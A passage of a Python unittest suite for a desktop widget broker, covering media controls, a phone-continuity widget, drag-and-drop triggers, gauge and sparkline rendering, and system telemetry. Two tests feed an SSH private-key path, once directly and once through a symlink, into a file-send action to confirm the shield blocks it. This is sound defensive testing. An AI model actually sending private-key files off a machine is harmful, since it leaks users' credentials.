        self.assertEqual((data['art_path'], data['progress']), (str(art), 42))
        self.assertNotIn('media.mpris', widgets.PRIVATE_LOCAL_SOURCES)

        for size in widgets.SIZE_DIMENSIONS:
            tree = widgets.solve_widget_layout(placed.bundle, size, data)['tree']
            controls = next(n['children'] for n in tree['children'] if n['type'] == 'row'
                            and n['children'][0]['type'] == 'button')
            self.assertEqual([b['label'] for b in controls], ['Prev', 'Pause', 'Next'])
            self.assertTrue(all(b['frame']['w'] >= 32 and b['frame']['h'] >= 32 for b in controls))

        self.assertTrue(broker.perform_widget_action(wid, 'media.play_pause')['ok'])
        paused = json.loads(fixture.read_text(encoding='utf-8'))
        self.assertFalse(paused['playing'])
        self.assertEqual(paused['last_action'], 'play_pause')
        self.assertEqual(placed.last_good_data['play_label'], 'Play')
        self.assertTrue(broker.perform_widget_action(wid, 'media.next')['ok'])
        self.assertEqual(json.loads(fixture.read_text(encoding='utf-8'))['track_index'], 4)
        self.assertTrue(broker.perform_widget_action(wid, 'media.previous')['ok'])
        self.assertEqual(json.loads(fixture.read_text(encoding='utf-8'))['track_index'], 3)
        fixture.write_text('{"empty": true}', encoding='utf-8')
        broker._refresh_all_visible(reason='mpris')
        self.assertIsNone(placed.last_good_data)
        empty = broker.snapshot_for_ui()['widgets'][0]['tree']['children']
        self.assertEqual(empty[1]['fullText'], 'Nothing playing — open Listen')
        self.assertEqual(empty[2]['action'], 'media.open_listen')
        with patch.object(broker, '_launch_desktop_target') as launch:
            self.assertTrue(broker.perform_widget_action(wid, empty[2]['action'])['ok'])
            launch.assert_called_once_with('Listen', [])

    def test_14_paired_phone_fixture_hotspot_drop_and_credential_shield(self) -> None:
        broker, root = self._widget_broker()
        downloads = root / 'Downloads'
        downloads.mkdir()
        photo = downloads / 'Camera.jpg'
        photo.touch()
        fixture = broker.runtime_dir / widgets.CONTINUITY_FIXTURE
        fixture.write_text(json.dumps({
            'device': 'Pixel 9', 'device_id': 'pixel', 'network': '5G', 'battery': 84,
            'hotspot_active': False, 'recent_file': 'Camera.jpg', 'recent_photo': str(photo),
        }), encoding='utf-8')
        wid = self._install_template(broker, 'continuity-phone', 'large')
        placed = broker._placed[wid]
        data = placed.last_good_data
        self.assertEqual((data['device'], data['battery'], data['status']), ('Pixel 9', 84, 'Connected · 5G'))
        self.assertEqual((data['recent_file'], data['recent_photo']), ('Camera.jpg', str(photo)))
        for size in widgets.SIZE_DIMENSIONS:
            tree = widgets.solve_widget_layout(placed.bundle, size, data)['tree']
            self.assertEqual(any(node['type'] == 'dropTarget' for node in tree['children']), size == 'large')

        self.assertTrue(broker.perform_widget_action(wid, 'continuity.toggle_hotspot')['ok'])
        self.assertEqual(placed.last_good_data['status'], 'Hotspot Active · 5G')
        self.assertEqual(placed.last_good_data['hotspot_label'], 'Disconnect')
        self.assertTrue(broker.perform_widget_action(wid, 'continuity.toggle_hotspot')['ok'])
        self.assertEqual(placed.last_good_data['hotspot_label'], 'Hotspot')
        self.assertTrue(broker.perform_widget_action(wid, 'continuity.send_files', dropped_paths=[str(photo)])['ok'])
        self.assertEqual(json.loads(fixture.read_text(encoding='utf-8'))['sent_files'], [str(photo)])

        secret = root / '.ssh' / 'id_ed25519'
        secret.parent.mkdir()
        secret.touch()
        linked = downloads / 'linked.jpg'
        linked.symlink_to(secret)
        for path in ('~/.ssh/id_ed25519', str(linked)):
            result = broker.perform_widget_action(wid, 'continuity.send_files', dropped_paths=[str(photo), path])
            self.assertFalse(result['ok'])
            self.assertEqual(json.loads(fixture.read_text(encoding='utf-8'))['sent_files'], [str(photo)])

    def test_15_wallpaper_drag_wake_trigger_placement_and_expiry(self) -> None:
        broker, root = self._widget_broker()
        folder = root / 'Folder'
        folder.mkdir()
        wake = {'op': 'wallpaper_drop_wake', 'active': True, 'paths': [str(folder), '~/.ssh/id_ed25519']}
        with patch.object(broker, '_ensure_host_process') as spawn, patch.object(broker, '_retire_host_if_idle') as retire:
            self.assertTrue(broker._handle_client_op(wake)['ok'])
            spawn.assert_called_once()
            state = broker.snapshot_for_ui()
            self.assertTrue(state['wallpaper_drop_active'])
            self.assertEqual(state['wallpaper_drop_paths'], [str(folder)])
            self.assertTrue(broker._should_keep_host_alive())

            broker._handle_client_op({'op': 'wallpaper_drop_wake', 'active': False})
            self.assertFalse(broker.snapshot_for_ui()['wallpaper_drop_active'])
            self.assertFalse(broker._should_keep_host_alive())
            retire.assert_called_once()

            trigger = broker.runtime_dir / widgets.WALLPAPER_DRAG_FILE
            trigger.write_text(json.dumps(wake), encoding='utf-8')
            with patch.object(widgets.threading, 'Timer', wraps=threading.Timer) as timer:
                broker._drain_trigger_files()
                timer.assert_called_once_with(12, broker._expire_wallpaper_drop, args=(broker._wallpaper_drop_until,))
            self.assertFalse(trigger.exists())
            self.assertTrue(broker.snapshot_for_ui()['wallpaper_drop_active'])
            expired_deadline = broker._wallpaper_drop_until
            broker._cancel_wallpaper_drop_timer()
            broker._expire_wallpaper_drop(expired_deadline)
            self.assertFalse(broker.snapshot_for_ui()['wallpaper_drop_active'])
            self.assertEqual(broker.snapshot_for_ui()['wallpaper_drop_paths'], [])
            self.assertEqual(retire.call_count, 2)

            broker._handle_client_op(wake)
            self.assertNotEqual(expired_deadline, broker._wallpaper_drop_until)
            broker._expire_wallpaper_drop(expired_deadline)
            self.assertTrue(broker.snapshot_for_ui()['wallpaper_drop_active'])
            placed = broker._handle_client_op({'op': 'drop_bind', 'paths': [str(folder)]})
            self.assertTrue(placed['ok'], placed)
            state = broker.snapshot_for_ui()
            self.assertEqual(state['widgets'][0]['widget_id'], placed['widget_id'])
            self.assertFalse(state['wallpaper_drop_active'])
            self.assertEqual(state['wallpaper_drop_paths'], [])

    @unittest.skipIf(widgets.Gio is None, 'Gio and GLib are required')
    def test_16_mpris_selects_playing_peer_and_refreshes_on_signal(self) -> None:
        broker, root = self._widget_broker()
        art = root / 'Local Cover.png'
        art.touch()
        paused = widgets.MPRIS_PREFIX + 'A'
        playing = widgets.MPRIS_PREFIX + 'B'
        props = {
            paused: {'PlaybackStatus': 'Paused'},
            playing: {
                'PlaybackStatus': 'Playing', 'Position': 50,
                'Metadata': {'xesam:title': 'Playing', 'xesam:artist': ['One', 'Two'],
                             'mpris:length': 200, 'mpris:artUrl': art.as_uri()},
            },
        }
        bus = Mock()
        bus.is_closed.return_value = False

        def call_sync(name, _path, _interface, method, *_args):
            if method == 'ListNames':
                return Mock(unpack=lambda: ([paused, playing],))
            if method == 'GetAll':
                return Mock(unpack=lambda: (props[name],))
            self.assertEqual(name, playing)
            self.assertEqual(method, 'Next')

        bus.call_sync.side_effect = call_sync
        with patch.object(widgets.Gio, 'bus_get_sync', return_value=bus) as get_bus:
            wid = self._install_template(broker, 'now-playing')
            self.assertTrue(broker.perform_widget_action(wid, 'media.next')['ok'])
            get_bus.assert_called_once()
        placed = broker._placed[wid]
        self.assertEqual(placed.last_good_data['progress'], 25)
        self.assertEqual(placed.last_good_data['artist'], 'One, Two')
        self.assertEqual(placed.last_good_data['art_path'], str(art))
        properties_changed = bus.signal_subscribe.call_args_list[0].args[-1]
        start_wakes = placed.wakeup_count
        properties_changed(bus, ':1.3', widgets.MPRIS_PATH, widgets.DBUS_PROPERTIES,
                           'PropertiesChanged', Mock(unpack=lambda: (widgets.MPRIS_PLAYER, {'Volume': 1}, [])))
        self.assertEqual(placed.wakeup_count, start_wakes)
        props[playing]['Metadata']['mpris:artUrl'] = 'https://example.test/art.png?key=secret'
        properties_changed(bus, ':1.3', widgets.MPRIS_PATH, widgets.DBUS_PROPERTIES,
                           'PropertiesChanged', Mock(unpack=lambda: (widgets.MPRIS_PLAYER, {}, ['Metadata'])))
        self.assertEqual(placed.wakeup_count, start_wakes + 1)
        self.assertEqual(placed.last_good_data['art_path'], '')

    @unittest.skipIf(widgets.GLib is None, 'GLib is required')
    def test_17_continuity_attaches_to_service_after_shell_startup(self) -> None:
        desktop = SimpleNamespace()
        broker, root = self._widget_broker(desktop)
        downloads = root / 'Downloads'
        downloads.mkdir()
        photo = downloads / 'Latest.png'
        photo.touch()
        device = {'id': 'phone', 'name': 'Pixel', 'category': 'phone', 'battery': 80, 'networkType': '5G'}
        prior = Mock()
        svc = SimpleNamespace(
            snapshot=lambda: {'pairedDevices': [device]},
            phone_hotspot=lambda: {'deviceId': 'phone', 'connected': False},
            on_change=prior, downloads_dir=downloads, _completed_drops=[],
        )
        desktop.continuity = svc
        main_context = widgets.GLib.MainContext.default()
        while main_context.pending():
            main_context.iteration(False)
        wid = self._install_template(broker, 'continuity-phone', 'large')
        placed = broker._placed[wid]
        self.assertEqual(placed.last_good_data['recent_file'], 'Ready for drops')
        svc._completed_drops.append({'filename': photo.name, 'path': str(photo), 'source_name': 'Pixel'})
        device['battery'] = 81
        svc.on_change()
        while main_context.pending():
            main_context.iteration(False)
        self.assertEqual(placed.last_good_data['battery'], 81)
        self.assertEqual(placed.last_good_data['recent_photo'], str(photo))
        prior.assert_called_once_with()
        broker.shutdown()
        self.assertIs(svc.on_change, prior)

    # ---- gauge and sparkline ------------------------------------------------

    @staticmethod
    def _bundle(*children, sample=None, sizes=('small', 'wide', 'large'), settings=None) -> dict:
        view = children[0] if len(children) == 1 and 'children' in children[0] else {'type': 'column', 'children': list(children)}
        return {'widget': 1, 'name': 'Instrument', 'sizes': list(sizes), 'sample': sample or {},
                'settings': settings or {}, 'empty': 'No reading', 'view': view}

    def _solve(self, node: dict, data: dict | None = None, size: str = 'small') -> dict:
        solved = widgets.solve_widget_layout(self._bundle(node), size, data or {}, now_ts=0)
        self.assertEqual(solved['errors'], [])
        return solved['tree']['children'][0]

    def _assert_matrix(self, bundle: dict) -> None:
        res = widgets.validate_widget_bundle(bundle)
        self.assertTrue(res['valid'], res['errors'])
        self.assertEqual(res['cell_count'], 12)
        self.assertLess(res['elapsed_ms'], 100.0)
        for cell in res['cells']:
            self.assertEqual((cell['clip_px'], cell['overlap_px']), (0.0, 0.0), cell['cell'])

    def _assert_gauge_inside_frame(self, node: dict) -> None:
        fr, dial = node['frame'], node['dial']
        reach = dial['radius'] + dial['stroke'] / 2 + 1.5
        self.assertGreaterEqual(dial['cx'] - reach, fr['x'] - 0.1)
        self.assertLessEqual(dial['cx'] + reach, fr['x'] + fr['w'] + 0.1)
        rows = [node[f'{key}Y'] for key in ('label', 'sublabel') if node[key]]
        self.assertGreaterEqual(min([dial['cy'] - reach, *(y - 8 for y in rows)]), fr['y'] - 0.1)
        drop = reach if node['style'] == 'ring' else dial['radius'] * math.sin(math.pi / 4) + dial['stroke'] / 2
        dial_bottom = dial['cy'] + drop
        self.assertLessEqual(max([dial_bottom, *(y + 8 for y in rows)]), fr['y'] + fr['h'] + 0.1)
        if node['label']:
            self.assertLessEqual(node['labelY'] + 8, dial['cy'] - reach + 0.1)
        if node['sublabel']:
            self.assertGreaterEqual(node['sublabelY'] - 8, dial_bottom - 0.1)

    def _paint(self, node: dict, scheme: str = 'light'):
        """Paint one solved node and return a pixel reader."""
        import cairo
        surface = cairo.ImageSurface(cairo.FORMAT_RGB24, 360, 360)
        ctx = cairo.Context(surface)
        pal = widgets._palette_colors(scheme)
        ctx.set_source_rgb(*widgets._hex_to_rgb(pal['surface']))
        ctx.paint()
        widgets._paint_resolved_tree_cairo(ctx, node, 0, 0, pal)
        surface.flush()
        data, stride = bytes(surface.get_data()), surface.get_stride()

        def pixel(x: float, y: float) -> str:
            at = int(y) * stride + int(x) * 4
            return '#{:02X}{:02X}{:02X}'.format(data[at + 2], data[at + 1], data[at])
        return pixel, pal

    @staticmethod
    def _dial_point(node: dict, fraction: float) -> tuple[float, float]:
        dial = node['dial']
        angle = math.radians(dial['start'] + fraction * dial['sweep'])
        return dial['cx'] + dial['radius'] * math.cos(angle), dial['cy'] + dial['radius'] * math.sin(angle)

    def test_18_gauge_fraction_value_and_threshold_resolution(self) -> None:
        def gauge(data=None, **node):
            return self._solve({'type': 'gauge', **node}, data)

        ring = gauge(fraction=0.25)
        self.assertEqual((ring['style'], ring['fraction'], ring['value'], ring['tone']), ('ring', 0.25, '25%', 'accent'))
        self.assertEqual((ring['dial']['start'], ring['dial']['sweep'], ring['dial']['active']), (-90.0, 360.0, 90.0))
        arc = gauge(style='arc', fraction=0.5, target=1.0)
        self.assertEqual((arc['dial']['start'], arc['dial']['sweep'], arc['dial']['active']), (135.0, 270.0, 135.0))
        self.assertEqual(arc['dial']['targetAngle'], 405.0)

        self.assertEqual(gauge({'c': 64}, current='$c')['fraction'], 0.64)
        self.assertEqual(gauge({'c': '30'}, valueNumeric='$c', min=20, max=40)['fraction'], 0.5)
        self.assertEqual(gauge({'f': 0.1, 'c': 90}, fraction='$f', current='$c')['fraction'], 0.1)
        self.assertEqual(gauge({'c': 500}, current='$c')['fraction'], 1.0)
        self.assertEqual(gauge({'c': -5}, current='$c')['fraction'], 0.0)
        self.assertEqual(gauge({'t': 7}, fraction=0.5, target='$t')['target'], 1.0)

        # Missing and unusable readings show a dash, never an invented 0%.
        for data in ({}, {'c': None}, {'c': 'n/a'}, {'c': float('nan')}, {'c': float('inf')}, {'c': True}, {'c': [1]}):
            empty = gauge(data, current='$c', thresholds={'danger': 0.0})
            self.assertEqual((empty['fraction'], empty['value'], empty['hasData'], empty['tone']),
                             (0.0, '—', False, 'accent'), data)
        self.assertEqual(gauge({'c': 5, 'm': 0}, current='$c', max='$m')['value'], '—')
        self.assertEqual(gauge({'c': 0}, current='$c')['value'], '0%')
        self.assertEqual(gauge({'v': '142 GB'}, fraction=0.4, value='$v')['fullValue'], '142 GB')

        limits = {'warning': 0.75, 'danger': 0.9}
        for fraction, tone in ((0.74, 'success'), (0.75, 'warning'), (0.89, 'warning'), (0.9, 'danger'), (1.0, 'danger')):
            self.assertEqual(gauge(fraction=fraction, tone='success', thresholds=limits)['tone'], tone)

        # A nearly full ring keeps a visible gap despite its round caps.
        self.assertLess(gauge(fraction=0.99)['dial']['active'], 350.0)
        self.assertEqual(gauge(fraction=1.0)['dial']['active'], 360.0)

    def test_19_gauge_schema_rejects_malformed_nodes(self) -> None:
        for extra, key in (
            ({'fraction': 0.5, 'style': 'pie'}, 'style'), ({'fraction': 0.5, 'style': ['ring']}, 'style'),
            ({}, 'fraction'), ({'fraction': 1.2}, 'fraction'), ({'fraction': '50%'}, 'fraction'),
            ({'fraction': True}, 'fraction'), ({'fraction': 0.5, 'target': -0.1}, 'target'),
            ({'current': float('nan')}, 'current'), ({'current': 5, 'min': 10, 'max': 10}, 'max'),
            ({'fraction': 0.5, 'thresholds': {'warning': 75}}, 'thresholds'),
            ({'fraction': 0.5, 'thresholds': {'warning': 0.9, 'danger': 0.5}}, 'thresholds'),
            ({'fraction': 0.5, 'thresholds': {'critical': 0.5}}, 'thresholds'),
            ({'fraction': 0.5, 'thresholds': 0.5}, 'thresholds'), ({'fraction': 0.5, 'tone': 'purple'}, 'tone'),
            ({'fraction': 0.5, 'keep': 6}, 'keep'),
        ):
            res = widgets.validate_widget_bundle(self._bundle({'type': 'gauge', **extra}))
            self.assertEqual([e['path'] for e in res['errors']], [f'view.children[0].{key}'], extra)
        for extra, key in (({'style': 'pie'}, 'style'), ({'deltaTone': 'red'}, 'deltaTone'),
                           ({'min': 'low'}, 'min'), ({'min': 5, 'max': 1}, 'max')):
            res = widgets.validate_widget_bundle(self._bundle({'type': 'sparkline', 'values': [1], **extra}))
            self.assertEqual([e['path'] for e in res['errors']], [f'view.children[0].{key}'], extra)

    def test_20_gauge_layout_matrix_in_columns_rows_and_grids(self) -> None:
        def gauge(style, **extra):
            return {'type': 'gauge', 'style': style, 'current': '$used', 'label': '$name', 'sublabel': '$note',
                    'unit': 'used', 'target': 0.8, 'thresholds': {'warning': 0.75, 'danger': 0.9}, **extra}

        sample = {'used': 64, 'name': 'Memory', 'note': '10 of 16 GB'}
        caption = {'type': 'text', 'text': '$name', 'role': 'caption', 'icon': 'chart'}
        for style in ('ring', 'arc'):
            for view in (
                {'type': 'column', 'children': [gauge(style)]},
                {'type': 'column', 'children': [caption, gauge(style)]},
                {'type': 'column', 'children': [caption, gauge(style), {'type': 'button', 'label': 'Open', 'action': 'app.open'}]},
                {'type': 'column', 'children': [caption, gauge(style, keep=2), {'type': 'list', 'items': '$name', 'max': 3, 'keep': 4}]},
                {'type': 'row', 'children': [gauge(style), {'type': 'column', 'children': [caption, caption]}]},
                {'type': 'row', 'children': [gauge(style), gauge(style), gauge(style)]},
                {'type': 'grid', 'columns': 4, 'children': [gauge(style)] * 4},
                {'type': 'stack', 'children': [gauge(style)]},
            ):
                bundle = self._bundle(view, sample=sample)
                self._assert_matrix(bundle)
                stress = widgets._stress_value(sample)
                for size in widgets.SIZE_DIMENSIONS:
                    for data in (sample, stress, {}):
                        pending = [widgets.solve_widget_layout(bundle, size, data)['tree']]
                        while pending:
                            node = pending.pop()
                            pending += node.get('children', [])
                            if node['type'] == 'gauge':
                                self._assert_gauge_inside_frame(node)

        # The dial uses the free height of a large card and gives way to fixed controls in a small one.
        plain = {'type': 'gauge', 'fraction': 0.5}
        self.assertGreater(self._solve(plain, size='large')['dial']['radius'], 90)
        buttons = [{'type': 'button', 'label': 'Go', 'action': 'app.open'}] * 2
        squeezed = widgets.solve_widget_layout(self._bundle(plain, *buttons), 'small', {})
        self.assertEqual(squeezed['errors'], [])
        self.assertGreaterEqual(squeezed['tree']['children'][0]['frame']['h'], 44)

    def test_21_gauge_cairo_pixels_and_contact_sheet(self) -> None:
        for style in ('ring', 'arc'):
            node = self._solve({'type': 'gauge', 'style': style, 'fraction': 0.5, 'target': 0.75, 'tone': 'success'}, size='large')
            for scheme in ('light', 'dark'):
                pixel, pal = self._paint(node, scheme)
                self.assertEqual(pixel(*self._dial_point(node, 0.25)), pal['success'])
                self.assertEqual(pixel(*self._dial_point(node, 0.9)), pal['track'])
                # The empty groove stays visible on the recessed card, and the reading stands out from it.
                self.assertGreaterEqual(widgets.wcag_contrast_ratio(pal['track'], pal['surface']), 1.5)
                for tone in ('accent', 'success', 'warning', 'danger'):
                    self.assertGreaterEqual(widgets.wcag_contrast_ratio(pal[tone], pal['track']), 3.0)
                self.assertEqual(pixel(*self._dial_point(node, 0.75)), pal['ink'])
                bottom = (node['dial']['cx'], node['dial']['cy'] + node['dial']['radius'])
                self.assertEqual(pixel(*bottom) == pal['surface'], style == 'arc')

        # The real font must fit the space the solver chose: "100%" is never shortened on a legible dial.
        import cairo
        ctx = cairo.Context(cairo.ImageSurface(cairo.FORMAT_RGB24, 8, 8))
        ctx.select_font_face('Inter', cairo.FONT_SLANT_NORMAL, cairo.FONT_WEIGHT_BOLD)
        for width in range(44, 201, 4):
            for unit in ('', 'used'):
                for fraction, digits in ((1.0, 3), (0.78, 2), (0.05, 1)):
                    node = widgets._resolve_gauge({'fraction': fraction, 'unit': unit},
                                                  {'x': 0, 'y': 0, 'w': width, 'h': 232}, {})
                    self.assertEqual(node['value'], node['fullValue'], width)
                    ctx.set_font_size(node['valueFontSize'])
                    drawn = digits * max(ctx.text_extents(d).x_advance for d in '0123456789') + ctx.text_extents('%').x_advance
                    self.assertLessEqual(drawn, node['valueW'], width)

        tiny = widgets._resolve_gauge({'fraction': 1.0}, {'x': 0, 'y': 0, 'w': 24, 'h': 24}, {})
        self.assertEqual((tiny['value'], tiny['fullValue']), ('', '100%'))

        with tempfile.TemporaryDirectory() as td:
            sheet = (self.shots_dir or Path(td)) / 'widgets-gauge-contact-sheet.png'
            item = next(c for c in widgets.builtin_catalog() if c['template_id'] == 'disk-instrument')
            res = widgets.validate_widget_bundle(item['bundle'], contact_sheet_path=sheet)
            self.assertTrue(res['valid'], res['errors'])
            surface = cairo.ImageSurface.create_from_png(str(sheet))
            data, stride = bytes(surface.get_data()), surface.get_stride()
            pal = widgets._palette_colors('light', accent_seed=widgets.DEFAULT_ACCENT)
            accent = bytes(reversed(bytes.fromhex(pal['accent'][1:])))
            danger = bytes(reversed(bytes.fromhex(pal['danger'][1:])))
            for left, width in ((24, 168), (220, 360), (616, 360)):
                for top, color in ((78, accent), (78 + 2 * 410, danger)):
                    hits = 0
                    for y in range(top + 36, top + 140):
                        row = data[y * stride + left * 4:y * stride + (left + width) * 4]
                        hits += sum(row[at:at + 3] == color for at in range(0, len(row), 4))
                    self.assertGreater(hits, 100)

    def test_22_sparkline_styles_header_and_scale(self) -> None:
        values = [2, None, 4, float('nan'), 0, 8]
        node = {'type': 'sparkline', 'values': '$v', 'label': 'Trend', 'current': '$c', 'delta': '$d'}
        plain = self._solve({'type': 'sparkline', 'values': [1, 2, 3], 'label': 'Trend', 'unit': 'm'})
        self.assertEqual((plain['style'], plain['current'], plain['delta'], plain['deltaTone'], plain['frame']['h']),
                         ('area', '3m', '', 'secondary', 54.0))
        self.assertEqual((plain['low'], plain['high']), (0.0, 3 * 1.08))

        bars = self._solve({**node, 'style': 'bars'}, {'v': values, 'c': '8', 'd': 12})
        self.assertEqual(bars['values'], [2.0, None, 4.0, None, 0.0, 8.0])
        self.assertEqual(bars['delta'], '+12')
        self.assertEqual([b['latest'] for b in bars['bars']], [False, False, False, True])
        slot = bars['plot']['w'] / len(values)
        self.assertEqual([int((b['x'] - bars['plot']['x']) / slot) for b in bars['bars']], [0, 2, 4, 5])
        self.assertEqual(bars['bars'][2]['h'], 2.0)     # an observed zero is not a gap
        for bar in bars['bars']:
            self.assertLessEqual(bar['y'] + bar['h'], bars['plot']['y'] + bars['plot']['h'] + 0.01)

        bounded = self._solve({**node, 'min': 10, 'max': 20}, {'v': [15]})
        self.assertEqual((bounded['low'], bounded['high']), (10.0, 20.0))
        signed = self._solve({**node, 'style': 'bars'}, {'v': [-4, 4]})
        below, above = signed['bars']
        self.assertAlmostEqual(above['y'] + above['h'], below['y'], places=1)
        self.assertEqual(self._solve({**node, 'min': '$lo', 'max': '$lo'}, {'v': [1], 'lo': 5})['high'], 6.0)
        json.dumps(bars, allow_nan=False)

        # Header boxes stay apart and inside the frame at every size, even with stress strings.
        for style in widgets.SPARKLINE_STYLES:
            sample = {'v': [3, 5, None, 9], 'c': '$12,450.75', 'd': '+12.4% vs last month'}
            styled = {**node, 'style': style, 'deltaTone': 'success'}
            self._assert_matrix(self._bundle(styled, sample=sample))
            self._assert_matrix(self._bundle({'type': 'row', 'children': [styled, styled]}, sample=sample))
            for size in widgets.SIZE_DIMENSIONS:
                for data in (sample, widgets._stress_value(sample), {}):
                    out = self._solve(styled, data, size)
                    label, delta, current = (out[f'{key}Box'] for key in ('label', 'delta', 'current'))
                    fr = out['frame']
                    self.assertGreaterEqual(label['x'], fr['x'])
                    self.assertLessEqual(label['x'] + label['w'], delta['x'] + 0.01)
                    self.assertLessEqual(delta['x'] + delta['w'], current['x'] + 0.01)
                    self.assertLessEqual(current['x'] + current['w'], fr['x'] + fr['w'] + 0.01)
        import cairo
        ctx = cairo.Context(cairo.ImageSurface(cairo.FORMAT_RGB24, 8, 8))
        for current, delta in (('9.0', '+12%'), ('$12,450', '+12.4%'), ('100%', '-0.4'), ('88888', '+100%')):
            out = self._solve(node, {'v': [3, 5], 'c': current, 'd': delta})
            self.assertEqual((out['current'], out['delta']), (current, delta))
            for key, size, weight in (('current', 12, cairo.FONT_WEIGHT_BOLD), ('delta', 11.5, cairo.FONT_WEIGHT_NORMAL)):
                ctx.select_font_face('Inter', cairo.FONT_SLANT_NORMAL, weight)
                ctx.set_font_size(size)
                digit = max(ctx.text_extents(d).x_advance for d in '0123456789')
                drawn = sum(digit if ch.isdecimal() else ctx.text_extents(ch).x_advance for ch in out[key])
                self.assertLessEqual(drawn, out[f'{key}Box']['w'], out[key])
        out = self._solve({**node, 'delta': '-0.4'}, {'v': [3, 5], 'c': '18°'})
        self.assertEqual((out['label'], out['delta'], out['current']), ('Trend', '-0.4', '18°'))

    def test_23_sparkline_cairo_breaks_at_gaps(self) -> None:
        def paint(style, values):
            node = self._solve({'type': 'sparkline', 'style': style, 'values': values, 'min': 0, 'max': 10}, size='wide')
            pixel, pal = self._paint(node)
            plot = node['plot']
            x = lambda index: plot['x'] + plot['w'] * index / (len(values) - 1)
            return pixel, pal, x, plot['y'] + plot['h'] / 2, plot['y'] + plot['h'] - 4

        def assert_near(actual, expected):      # a 1.75 px stroke is antialiased
            pairs = zip(widgets._hex_to_rgb(actual), widgets._hex_to_rgb(expected))
            self.assertLess(max(abs(a - b) for a, b in pairs), 0.2, (actual, expected))

        # Constant half-height data: the missing middle sample leaves the card color on both sides of it.
        for style in ('area', 'line'):
            pixel, pal, x, line_y, area_y = paint(style, [5, 5, None, 5, 5])
            assert_near(pixel(x(0.5), line_y), pal['accent'])
            for index in (1.5, 2, 2.5):
                self.assertEqual(pixel(x(index), line_y), pal['surface'])
                self.assertEqual(pixel(x(index), area_y), pal['surface'])
            self.assertEqual(pixel(x(0.5), area_y) == pal['surface'], style == 'line')
            pixel, pal, x, line_y, _ = paint(style, [5, None, 5, None, 5])     # isolated samples are dots
            assert_near(pixel(x(2), line_y), pal['accent'])
            self.assertEqual(pixel(x(1), line_y), pal['surface'])

        node = self._solve({'type': 'sparkline', 'style': 'bars', 'values': [5, None, 5, 5], 'min': 0, 'max': 10}, size='wide')
        pixel, pal = self._paint(node)
        colors = [pixel(bar['x'] + bar['w'] / 2, bar['y'] + bar['h'] / 2) for bar in node['bars']]
        self.assertEqual(colors[-1], pal['accent'])
        self.assertEqual(colors[0], colors[1])
        self.assertNotIn(colors[0], (pal['accent'], pal['surface']))
        slot = node['plot']['w'] / 4
        self.assertEqual(pixel(node['plot']['x'] + slot * 1.5, node['plot']['y'] + node['plot']['h'] - 4), pal['surface'])

    def test_24_studio_synthesizes_gauges_and_charts(self) -> None:
        def primitive(bundle, kind):
            pending = [bundle['view']]
            while pending:
                node = pending.pop()
                if node['type'] == kind:
                    return node
                pending += node.get('children', [])
            self.fail(f"No {kind} in {bundle['name']}")

        with tempfile.TemporaryDirectory() as td:
            broker = widgets.WidgetBroker(widgets_dir=Path(td) / 'widgets', runtime_dir=Path(td) / 'run')
            self.addCleanup(broker.shutdown)
            for prompt, kind, style, source in (
                ('Show free storage as a gauge', 'gauge', 'arc', 'system.disk'),
                ('Disk space ring', 'gauge', 'ring', 'system.disk'),
                ('CPU usage dial', 'gauge', 'arc', 'system.telemetry'),
                ('RAM gauge', 'gauge', 'ring', 'system.telemetry'),
                ('Laptop battery ring', 'gauge', 'ring', 'system.telemetry'),
                ('CPU and memory gauges', 'gauge', 'ring', 'system.telemetry'),
                ('System monitor', 'gauge', 'ring', 'system.telemetry'),
                ('Headphone battery gauge', 'gauge', 'ring', 'none'),
                ('Phone battery gauge', 'gauge', 'ring', 'continuity.peer'),
                ('Data quota: 42 of 100 GB', 'gauge', 'ring', 'none'),
                ('Track water with a ring', 'gauge', 'ring', 'habit.checkin'),
                ('Build a bar chart of my spending', 'sparkline', 'bars', 'none'),
                ('Weather temperature line chart', 'sparkline', 'line', 'none'),
                ('Track my portfolio trend', 'sparkline', 'area', 'none'),
                ('Daily habit bar chart', 'sparkline', 'bars', 'habit.checkin'),
            ):
                res = broker.generate_studio_draft(prompt)
                self.assertTrue(res['ok'] and res['validation']['valid'], (prompt, res))
                self.assertEqual(res['validation']['cell_count'], 12)
                self.assertEqual((primitive(res['bundle'], kind).get('style', 'area'), res['bundle']['source']['type']),
                                 (style, source), prompt)

            refined = broker.generate_studio_draft('Make it a line chart', refine=True)
            self.assertEqual(primitive(refined['bundle'], 'sparkline')['style'], 'line')

        # A gauge without a live source shows no reading until the user supplies one.
        def reading(prompt, **settings):
            bundle, _, _ = widgets.synthesize_widget_locally(prompt)
            tree = widgets.solve_widget_layout(bundle, 'small', bundle['sample'], settings=settings)['tree']
            return tree['children'][1]
        self.assertEqual(reading('Server CPU gauge')['value'], '—')
        self.assertEqual(reading('Server CPU gauge', reading='91')['tone'], 'danger')
        self.assertEqual(reading('Mouse battery gauge', reading='95')['tone'], 'success')
        quota = reading('Data quota: 42 of 60 GB')
        self.assertEqual((quota['fraction'], quota['value'], quota['sublabel']), (0.7, '42', 'of 60 GB'))
        # Prompts that merely contain these words keep their own widgets.
        self.assertEqual(widgets.synthesize_widget_locally('Countdown to ring fitting')[0]['source']['type'], 'clock')
        self.assertEqual(widgets.synthesize_widget_locally('Weather in Chicago')[0]['name'], 'Chicago Sky')

    # ---- system telemetry --------------------------------------------------

    @staticmethod
    def _telemetry_fixture(root: Path) -> tuple[widgets.SystemTelemetry, list[float]]:
        proc, power, clock = root / 'proc', root / 'power', [100.0]
        proc.mkdir()
        power.mkdir()
        (proc / 'stat').write_text('cpu  400 0 100 1400 100 0 0 0 50 0\ncpu0 1\ncpu1 1\ncpu2 1\ncpu3 1\nintr 5\n')
        (proc / 'loadavg').write_text('1.00 0.50 0.25 1/200 4242\n')
        (proc / 'meminfo').write_text('MemTotal:       16777216 kB\nMemFree: 1 kB\nMemAvailable:    4194304 kB\n')
        return widgets.SystemTelemetry(proc, power, lambda: clock[0]), clock

    @staticmethod
    def _battery(root: Path, name: str, capacity: str, status: str) -> None:
        pack = root / 'power' / name
        pack.mkdir(exist_ok=True)
        (pack / 'capacity').write_text(capacity + '\n')
        (pack / 'status').write_text(status + '\n')

    def test_25_telemetry_reads_cpu_memory_and_battery(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            source, clock = self._telemetry_fixture(root)
            with patch.object(subprocess, 'Popen', side_effect=AssertionError('started a process')):
                first = source.read()
            # One-minute load on four threads stands in until there are two samples.
            self.assertEqual((first['cpu_pct'], first['cpu_detail']), (25, '4 threads'))
            self.assertEqual((first['memory_pct'], first['memory_detail']), (75, '12.0 of 16.0 GiB'))
            self.assertEqual((first['battery_pct'], first['battery_line']), (None, 'AC power'))

